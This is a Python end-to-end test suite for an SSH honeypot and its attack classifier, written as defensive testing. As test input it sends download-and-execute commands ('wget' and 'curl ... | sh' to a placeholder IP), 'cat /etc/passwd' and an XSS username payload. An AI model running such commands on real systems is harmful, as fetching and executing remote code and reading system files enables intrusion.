"""End-to-end: real honeypot process, real SSH clients, real logs, real classifier."""

import json
import os
import socket
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path

import paramiko

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from classifier import classifier as clf  # noqa: E402


def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def wait_for(predicate, timeout=15.0, interval=0.1):
    end = time.monotonic() + timeout
    while time.monotonic() < end:
        value = predicate()
        if value:
            return value
        time.sleep(interval)
    return None


class HoneypotE2E(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        cls.log_dir = Path(cls.tmp.name) / "logs"
        cls.log_dir.mkdir()
        cls.port = free_port()
        env = dict(os.environ, VENOM_LOG_DIR=str(cls.log_dir))
        cls.proc = subprocess.Popen(
            [sys.executable, str(ROOT / "honeypots" / "ssh_honeypot.py"),
             "--host", "127.0.0.1", "--port", str(cls.port), "--key", str(Path(cls.tmp.name) / "host_key.pem")],
            env=env, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
        )

        def listening():
            try:
                socket.create_connection(("127.0.0.1", cls.port), timeout=0.5).close()
                return True
            except OSError:
                return False

        if not wait_for(listening, timeout=30):
            cls.proc.kill()
            raise RuntimeError("honeypot did not start:\n" + cls.proc.stdout.read().decode(errors="replace"))
        # The probe above is itself a (scanner) connection; let it land in the log.
        wait_for(lambda: cls.read_sessions(), timeout=10)

    @classmethod
    def tearDownClass(cls):
        cls.proc.terminate()
        try:
            cls.proc.wait(timeout=10)
        except subprocess.TimeoutExpired:
            cls.proc.kill()
        cls.tmp.cleanup()

    @classmethod
    def read_sessions(cls):
        out = []
        for p in sorted(cls.log_dir.glob("ssh_honeypot_*.jsonl")):
            for line in p.read_text().splitlines():
                if line.strip():
                    out.append(json.loads(line))
        return out

    # -- helpers --------------------------------------------------------------
    def _client(self, username, password):
        c = paramiko.SSHClient()
        c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        c.connect("127.0.0.1", port=self.port, username=username, password=password,
                  look_for_keys=False, allow_agent=False, timeout=10, banner_timeout=10, auth_timeout=10)
        return c

    def _shell(self, username, password, commands, wait=0.6):
        c = self._client(username, password)
        chan = c.invoke_shell()
        chan.settimeout(5)
        time.sleep(0.4)
        chan.recv(4096)
        transcript = b""
        for cmd in commands:
            chan.send(cmd + "\n")
            time.sleep(wait)
            while chan.recv_ready():
                transcript += chan.recv(4096)
        c.close()
        return transcript.decode(errors="replace")

    def _find(self, predicate, timeout=10):
        def look():
            for r in self.read_sessions():
                if predicate(r):
                    return r
            return None
        return wait_for(look, timeout)

    # -- tests ----------------------------------------------------------------
    def test_heartbeat_reports_the_listening_port(self):
        hb = wait_for(lambda: (self.log_dir / "heartbeat.json").exists() and
                      json.loads((self.log_dir / "heartbeat.json").read_text()))
        self.assertEqual(hb["port"], self.port)
        self.assertEqual(hb["pid"], self.proc.pid)

    def test_shell_session_is_logged_and_classified_discovery(self):
        out = self._shell("e2euser", "pw-e2e-1", ["whoami", "id", "cat /etc/passwd"])
        self.assertIn("e2euser", out)
        rec = self._find(lambda r: any(a["username"] == "e2euser" for a in r["auth_attempts"]))
        self.assertIsNotNone(rec, "session never reached the log")
        self.assertEqual([c["input"] for c in rec["commands"]], ["whoami", "id", "cat /etc/passwd"])
        s = clf.classify([clf.parse_record(rec)])[0]
        self.assertEqual(s.label, clf.DISCOVERY)

    def test_payload_session_is_classified_intrusion(self):
        self._shell("e2eroot", "pw-e2e-2", ["wget http://203.0.113.9/x.sh", "chmod +x x.sh"], wait=1.0)
        rec = self._find(lambda r: any(a["username"] == "e2eroot" for a in r["auth_attempts"]))
        self.assertIsNotNone(rec)
        s = clf.classify([clf.parse_record(rec)])[0]
        self.assertEqual(s.label, clf.INTRUSION)

    def test_exec_mode_command_is_captured(self):
        c = self._client("execuser", "pw-e2e-3")
        c.exec_command("uname -a; curl http://203.0.113.9/a | sh")
        c.close()
        rec = self._find(lambda r: any(a["username"] == "execuser" for a in r["auth_attempts"]))
        self.assertIsNotNone(rec)
        self.assertEqual(rec["disconnect_reason"], "exec_command")
        s = clf.classify([clf.parse_record(rec)])[0]
        self.assertEqual(s.label, clf.INTRUSION)

    def test_raw_tcp_probe_is_scanner_not_brute_force(self):
        before = len(self.read_sessions())
        for _ in range(8):  # an obvious flood of credential-less connects from one IP
            s = socket.create_connection(("127.0.0.1", self.port), timeout=5)
            s.close()
        wait_for(lambda: len(self.read_sessions()) >= before + 8)
        sessions, _ = clf.load_sessions(self.log_dir)
        probes = [x for x in sessions if x.password_attempts == 0 and not x.commands]
        self.assertGreaterEqual(len(probes), 8)
        self.assertTrue(all(x.label == clf.SCANNER for x in probes))

    def test_hostile_username_is_stored_verbatim_and_safely(self):
        evil = "<img src=x onerror=alert(1)>"
        self._client(evil, "pw").close()
        rec = self._find(lambda r: any(a["username"] == evil for a in r["auth_attempts"]))
        self.assertIsNotNone(rec)
        d = clf.classify([clf.parse_record(rec)])[0].to_dict()
        self.assertEqual(d["username"], evil)  # data, rendered with textContent by the console

    def test_each_session_is_logged_exactly_once(self):
        self._shell("onceuser", "pw", ["whoami", "exit"])
        time.sleep(1.5)
        hits = [r for r in self.read_sessions() if any(a["username"] == "onceuser" for a in r["auth_attempts"])]
        self.assertEqual(len(hits), 1)
        ids = [r["session_id"] for r in self.read_sessions()]
        self.assertEqual(len(ids), len(set(ids)))

    def test_per_ip_connection_cap_drops_excess_and_recovers(self):
        cap = 10  # MAX_CONNECTIONS_PER_IP
        held = []
        try:
            for _ in range(cap + 6):
                try:
                    held.append(socket.create_connection(("127.0.0.1", self.port), timeout=5))
                except OSError:
                    pass
            time.sleep(1.0)
            # Connections beyond the cap are closed by the server: reading yields EOF at once.
            dropped = 0
            for s in held:
                s.settimeout(0.5)
                try:
                    if s.recv(1) == b"":
                        dropped += 1
                except socket.timeout:
                    pass          # still open and waiting on our banner (within cap)
                except OSError:
                    dropped += 1
            self.assertGreaterEqual(dropped, 5, "connections beyond the per-IP cap were not dropped")
        finally:
            for s in held:
                s.close()

        # Slots must be released (no leak / double-release): a normal login works again.
        def can_login():
            try:
                self._client("recovered", "pw").close()
                return True
            except Exception:
                return False
        self.assertTrue(wait_for(can_login, timeout=20), "limiter did not recover after connections closed")
        self.assertIsNone(self.proc.poll(), "honeypot died under connection pressure")

    def test_oversized_line_is_bounded(self):
        c = self._client("longline", "pw")
        chan = c.invoke_shell()
        chan.settimeout(5)
        time.sleep(0.4)
        chan.recv(4096)
        chan.send("A" * 20000 + "\n")
        time.sleep(1.0)
        c.close()
        rec = self._find(lambda r: any(a["username"] == "longline" for a in r["auth_attempts"]))
        self.assertIsNotNone(rec)
        self.assertLessEqual(len(rec["commands"][0]["input"]), 1024)


if __name__ == "__main__":
    unittest.main()
